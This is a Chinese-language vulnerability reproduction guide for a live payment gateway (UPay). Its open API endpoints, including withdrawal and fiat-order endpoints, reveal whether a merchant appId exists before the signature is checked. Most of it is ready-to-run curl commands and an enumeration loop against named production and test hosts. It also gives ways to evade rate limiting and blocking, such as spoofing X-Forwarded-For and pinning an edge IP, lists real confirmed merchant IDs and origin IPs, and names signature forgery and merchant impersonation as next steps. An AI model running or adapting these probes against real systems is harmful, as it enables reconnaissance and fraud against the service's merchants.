# UPay 开放 API 商户查库先于验签 —— 零凭据 appId 存在性 oracle

## 一句话

`/v1/api/open/*` 多个端点**先按 `appId` 查商户表、命中后才校验 `signature`**，两种失败返回可区分的业务码：

| 条件 | HTTP | 响应体 |
|---|---|---|
| 缺 `signature` | 200 | `{"code":"10000","message":"Bad request","data":"Signature must be at least 32 characters in length","requestId":"..."}` |
| `appId` 存在 + 错签名 | 200 | `{"code":"10009","message":"Invalid signature","data":null,"requestId":"..."}`（≈113B） |
| `appId` 不存在 + 同一错签名 | 200 | `{"code":"20003","message":"Merchant not exist","data":null,"requestId":"..."}`（≈114B） |
| `appId` 长度 <8 | 200 | `{"code":"10000","message":"Bad request","data":"AppId must be at least 8 characters in length"}` |

→ **20003 / 10009 是精确布尔判定**，零凭据即可确认任意 appId 是否是本站真实商户。

覆盖端点：
- `POST /v1/api/open/order/queryall` —— 订单查询面（prod + api-test 均注册）
- `POST /v1/api/open/withdraw/apply` —— **提现申请（资金出款面）**（prod + api-test 均注册）
- `POST /v1/api/open/ramp/apply` —— **法币下单（资金出款面）**（仅 api-test 注册；prod 同路径 404）

## 前置条件

- 可达 `https://api.upay.ink`（同构 `https://api-test.upay.ink`）。
- 零账号、零 Cookie、零 `appSecret`、零 token、**不需要** `X-Captcha-Result`（该头只在 `/v1/api/open/auth/*` 参与）。
- 仅需一个长度 ≥8 的 appId 候选字符串（该字段是 **8 位定长**：swagger `dto.OrderQueryAllReq` 里 `appId minLength=maxLength=8`，全空间不可穷举，所以 oracle 的价值是"让盲猜变成可验证命中"）。
- 网络：`curl --noproxy '*'` 直连。prod 若解析/边缘不稳，用 `--resolve <host>:443:<edge_ip>` 固定 CloudFront 边缘（不修改系统 DNS，也不直连源站）；api-test 一般用系统解析即可。
- 节奏：串行 ≥3s/发，避免触发该边缘的统一拦截层（403/919）。

### ⚠ 必须带客户端 IP 头（否则 204 空体 = 最容易吃的假阴性）

```text
不带任何客户端 IP 头          → HTTP/1.1 204 No Content / 0B（软限流降级：无 body、无 X-Result-Code）
带 X-Forwarded-For: 10.77.0.1 → HTTP/1.1 200 OK / 113B / X-Result-Code: 10009
```

不带 XFF 时把 204/0B 误读成"端点不存在 / 被下线"是本端点最常见的错误结论。

## 复现步骤（每步都记录回显）

```bash
A='https://api.upay.ink'; T='https://api-test.upay.ink'
J='Content-Type: application/json'
R=(--noproxy '*' -sS -k -m 25 -H "$J" -H 'X-Forwarded-For: 10.77.0.1')
SIG=$(printf '0%.0s' $(seq 1 32))    # 32 个 0，任意必错签名

# ── 步骤 0：结构基线 —— 证明端点强制要求 signature
curl "${R[@]}" -X POST "$A/v1/api/open/order/queryall" \
  -d '{"appId":"<8位appId>","pageNo":"1","pageSize":"10"}'
# 期望 200/155B：{"code":"10000","message":"Bad request","data":"Signature must be at least 32 characters in length"}

# ── 步骤 1：真实 appId + 错签名 → 走到验签
curl "${R[@]}" -X POST "$A/v1/api/open/order/queryall" \
  -d "{\"appId\":\"<已知存在的appId>\",\"pageNo\":\"1\",\"pageSize\":\"10\",\"signature\":\"$SIG\"}"
# 期望 200/113B：{"code":"10009","message":"Invalid signature","data":null}

# ── 步骤 2：随机 appId + 同一错签名 → 验签前被拦
curl "${R[@]}" -X POST "$A/v1/api/open/order/queryall" \
  -d "{\"appId\":\"zz9q8w7e\",\"pageNo\":\"1\",\"pageSize\":\"10\",\"signature\":\"$SIG\"}"
# 期望 200/114B：{"code":"20003","message":"Merchant not exist","data":null}

# ── 步骤 3：可枚举性（点值抽样，11 个随机 8 位 appId，间隔 ≥3s）
for id in zz9q8w7e Qp3LmNvT 00000000 Ry7Tk2Wq Mn4Bv8Xs Lp9Cd3Fg Zt6Hj1Ku Wq2Er7Yp Bn5Mc9Va Yh6Jk4Nw Tq8Wm3Zn; do
  code=$(curl "${R[@]}" -X POST "$A/v1/api/open/order/queryall" \
    -d "{\"appId\":\"$id\",\"pageNo\":\"1\",\"pageSize\":\"10\",\"signature\":\"$SIG\"}" | sed -n 's/.*"code":"\([0-9]*\)".*/\1/p')
  echo "$id -> $code"; sleep 3
done
# 期望 11/11 均为 20003（含 00000000），期间无 403/919

# ── 步骤 4：跨环境交叉验证（可选但很有说服力）
curl "${R[@]}" -X POST "$T/v1/api/open/order/queryall" \
  -d "{\"appId\":\"<prod 侧确认存在的 appId>\",\"pageNo\":\"1\",\"pageSize\":\"10\",\"signature\":\"$SIG\"}"
# 期望 20003 —— 同一 appId 在 prod 存在、在 test 不存在，说明两环境商户表独立

# ── 步骤 5：阳性对照（排除"边缘层伪造 200"与"全站异常"）
curl "${R[@]}" "$A/v1/api/open/systemconfig/list"
# 期望 200/146B：{"code":"1","message":"success","data":[{"name":"siteName","value":"UPay"}...]}
```

## 最强判据：**固定同一个随机 signature，只改 appId**（单变量对照）

```bash
SIGR='D9012224F941922C3129E3B880A75CEB'   # 随机 32 位 hex，必然过不了验签
# A1) 谎造 appId → 20003   （查商户表阶段就失败）
curl "${R[@]}" -X POST "$T/v1/api/open/order/queryall" \
  -d "{\"appId\":\"Zz9Qx7Wm\",\"pageNo\":\"1\",\"pageSize\":\"1\",\"signature\":\"$SIGR\"}"
#   200 / 114B {"code":"20003","message":"Merchant not exist","data":null}
# A2) 真实 appId → 10009   （商户已查到，进验签层才失败）
curl "${R[@]}" -X POST "$T/v1/api/open/order/queryall" \
  -d "{\"appId\":\"GbuOVtKF\",\"pageNo\":\"1\",\"pageSize\":\"1\",\"signature\":\"$SIGR\"}"
#   200 / 113B {"code":"10009","message":"Invalid signature","data":null}
```

两条请求体除 `appId` 外逐字节相同，signature 恒定 ⇒ 唯一自变量只剩 appId，两码干净二分即存在性 oracle，
同时**证明执行顺序是「先查商户表、后验签」**（20003 早于 10009）。

> 注意：该顺序**不可外推**到同产品其它端点/环境。历史上 order/create 一侧观测到"先校验 signature"的相反表述，两者不矛盾但也不能互推 —— 每个端点单独复验。

## 判据汇总

- **存在**：`code=10009`（Invalid signature），≈113B。
- **不存在**：`code=20003`（Merchant not exist），≈114B。
- **结构失败**：`code=10000`（signature / appId 长度等字段文案）—— 与存在性无关，不能计入结论。
- 单次结论不稳定时重复 2 次；真正存在性判定应在 ≥3 次独立请求中保持一致。

## 资金出款面（同根因，判定码与体积完全一致）

### withdraw/apply 逐层补必填（appId 用随机值即可，前 6 步都不判商户）

```text
{}                                       → 10000 AppId must be at least 8 characters in length
+ appId(8位)                             → 10000 MerchantOrderNo must be at least 14 characters in length
+ merchantOrderNo(16位)                  → 10000 ChainType must be one of [1 2]
+ chainType:"1"                          → 10000 ToAddress must be at least 32 characters   （crypto:"-1" 未被拒 → crypto 不做数值校验）
+ toAddress(32个x)                       → 10000 NotifyURL is a required field
+ notifyUrl:"x"                          → 10000 Signature must be at least 32 characters   ← 只是结构层，不是求值点
+ signature(32个0)                       → 分叉：真实 appId → 10009 / 随机 appId → 20003
```

```bash
A='https://api.upay.ink'
BODY='"merchantOrderNo":"PROBE0000000000","chainType":"1","crypto":"-1","toAddress":"xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx","notifyUrl":"x"'
curl "${R[@]}" -X POST "$A/v1/api/open/withdraw/apply" -d "{\"appId\":\"<已知存在>\",$BODY,\"signature\":\"$SIG\"}"   # 200/113B 10009
curl "${R[@]}" -X POST "$A/v1/api/open/withdraw/apply" -d "{\"appId\":\"zz9q8w7e\",$BODY,\"signature\":\"$SIG\"}"    # 200/114B 20003
```

### ramp/apply（仅 api-test；prod 同路径 200/18B "404 page not found"）

```bash
RB='"merchantOrderNo":"PROBE0000000000","chainType":"1","toAddress":"xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx","notifyUrl":"http://127.0.0.1/probe","products":[{"name":"p","description":"d","quantity":"0","fiatAmount":"0","fiatCurrency":"USD"}],"fiatAmount":"0","fiatCurrency":"USD"'
curl "${R[@]}" -X POST "$T/v1/api/open/ramp/apply" -d "{\"appId\":\"<候选>\",$RB,\"signature\":\"$SIG\"}"
```

## 失败时的常见原因

1. **缺客户端 IP 头**：返回 `204 / 0B`（软限流降级），被误读成"端点不存在"。补 `X-Forwarded-For: 10.77.0.1` 即可。
2. **走代理**：平台 mitm 代理或对端边缘会改写响应 / TLS EOF / 403 → 全盘阴性。必须 `--noproxy '*'`（python 用 `trust_env=False`）。
3. **请求过快**：>1 req/s 连续打会触发边缘统一拦截层，返回 403 或 919 页面（非 JSON）→ 误判为"不存在"。降到 ≥3s。
4. **appId 长度不足 8**：返回 10000 结构错误，容易误读成"被拦"。
5. **把 10000 当成弱点**：签名缺失被拒只说明端点强制验签，不代表不验签；真正的缺陷是**验签顺序在查商户之后**。
6. **跨环境混淆**：prod 与 api-test 的商户表独立，同一 appId 在两端结论不同属正常，不要当成"偶发"。
7. **ramp/apply 在 prod 恒 404**：那不是拦封，是路由未注册；同构验证去 api-test。

## 影响与利用位置

- 该 oracle 的产物是**已确认存在的 appId 清单**，本身不访问控制验证、不取值、不留写操作。
- 价值在于链路前置：任何来源的 appId 候选（仓库 ddl.sql 种子、前端 bundle、商户文档、历史泄漏）都可零凭据确认是否真实存在，再把后续的签名伪造 / 弱 appSecret 验证 / 商户冒用建单从"盲猜"收敛为"只打确认存在的商户"。
- 亦可用来判定某商户属于 **prod 还是 test**（两环境商户表独立，同 appId 两侧码不同）。
- **资金面价值更高**：`withdraw/apply` 是提现申请、`ramp/apply` 是法币下单，oracle 直接落在出款链路而非查询链路。
- 同产品内 `/v1/api/open/order/query` 对本轮随机 18 位单号直接回 `20014 Order not exist`（不验签也不查商户），说明该网关各端点的验签策略并不统一。
- **边界声明**：未持有任何真实 appSecret，未尝试绕过或伪造验签，未做凭据强度验证，未构造任何可落库的提现/下单体（金额恒 -1 或 0、地址恒 32 个 x、notifyUrl 恒 "x"/127.0.0.1 不可达），不涉及真实资金。泄露的仅是"该商户存在"一位信息 —— 因此定级 low~medium，不是高危。

## 关键观测值（可能随商户/环境轮换，仅供交叉核对）

- prod 侧确认存在：`joz4QnND`（多次独立复现）
- api-test 侧确认存在：`GbuOVtKF`；`joz4QnND` 在 api-test 为 20003（反向亦然）
- CloudFront 边缘举例：`18.245.86.43`（用 `--resolve` 钉住，不改 DNS）；api-test 源站 `13.215.180.202`
- 响应 `Content-Type: application/json; charset=utf-8`，均为 Go 源站 JSON 体；响应头带 `X-Result-Code` 可直接读业务码

## 通用于同族产品的识别口诀

支付网关「商户 ID / appId 存在性 oracle」通常具备三特征，命中即可快速定性：
1. 缺凭据字段时返回**结构错误**（说明字段被消费）；
2. 补上任意必错的凭据（全 0 签名）后，**真实 ID → 签名类错误**、**随机 ID → 商户不存在类错误**；
3. 两者响应体积/文案稳定可分，且换成另一环境/另一域名仍同构。

## 附带健壮性缺陷（不构成绕过）

api-test 侧 `ramp/apply` 在 `products: []`（空数组）时：真实 appId + 任意 32 位签名恒回 `HTTP 500 {"code":"10003","message":"Service inner error"}`（5/5 一致），而随机 appId 同样空 products 回 `200/20003` —— 疑似真实商户分支上的 nil slice 解引用 panic。同产品其它"空数组必填字段"可能同样可触发。

## 复用纪律

只做点值抽样（本地字典 / 外泄 appId 列表 / 前端 bundle 提取），**禁止大范围顺序枚举** 8 位空间。